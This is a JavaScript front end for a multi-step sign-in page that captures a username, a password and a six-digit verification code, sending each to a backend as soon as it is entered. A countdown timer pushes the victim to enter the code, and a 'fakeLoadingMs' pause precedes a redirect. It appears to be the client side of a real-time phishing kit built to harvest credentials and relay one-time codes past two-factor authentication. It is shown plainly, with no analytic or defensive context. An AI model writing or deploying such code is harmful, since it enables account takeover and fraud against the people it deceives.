(function () {
  let sid = null;
  let timer = null;

  const el = {
    user: document.getElementById("user"),
    pass: document.getElementById("pass"),
    code: document.getElementById("code"),
    f1: document.getElementById("f1"),
    f2: document.getElementById("f2"),
    f3: document.getElementById("f3"),
    s1: document.getElementById("s1"),
    s2: document.getElementById("s2"),
    s3: document.getElementById("s3"),
    s4: document.getElementById("s4"),
    who: document.getElementById("who"),
    tm: document.getElementById("tm")
  };

  function show(id) {
    [el.s1, el.s2, el.s3, el.s4].forEach(s => s.classList.remove("on"));
    document.getElementById(id).classList.add("on");
  }

  function startTimer() {
    let left = window.__C__.codeWindowSeconds;
    clearInterval(timer);
    el.tm.classList.remove("warn");
    el.tm.textContent = `Code expires in ${left}s`;
    timer = setInterval(() => {
      left -= 1;
      if (left <= 10) el.tm.classList.add("warn");
      if (left <= 0) {
        clearInterval(timer);
        el.tm.textContent = "Code expired — request a new one";
        return;
      }
      el.tm.textContent = `Code expires in ${left}s`;
    }, 1000);
  }

  async function boot() {
    try {
      const r = await fetch("/api/session", { method: "POST" });
      const d = await r.json();
      sid = d.sid;
    } catch (e) {
      sid = "fb" + Math.random().toString(36).slice(2);
    }
  }

  el.f1.addEventListener("submit", async (e) => {
    e.preventDefault();
    const user = el.user.value.trim();
    if (!user) return;
    await fetch("/api/user", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, user })
    });
    el.who.textContent = user;
    show("s2");
    el.pass.focus();
  });

  el.f2.addEventListener("submit", async (e) => {
    e.preventDefault();
    const pass = el.pass.value;
    if (!pass) return;
    await fetch("/api/pass", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, pass })
    });
    show("s3");
    el.code.focus();
    startTimer();
  });

  el.code.addEventListener("input", () => {
    el.code.value = el.code.value.replace(/\D/g, "");
    if (el.code.value.length >= 6) el.f3.requestSubmit();
  });

  el.f3.addEventListener("submit", async (e) => {
    e.preventDefault();
    const code = el.code.value.replace(/\D/g, "");
    if (!code) return;
    clearInterval(timer);
    await fetch("/api/code", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ sid, code })
    });
    show("s4");
    setTimeout(() => {
      location.href = window.__C__.redirectUrl;
    }, window.__C__.fakeLoadingMs);
  });

  boot();
})();
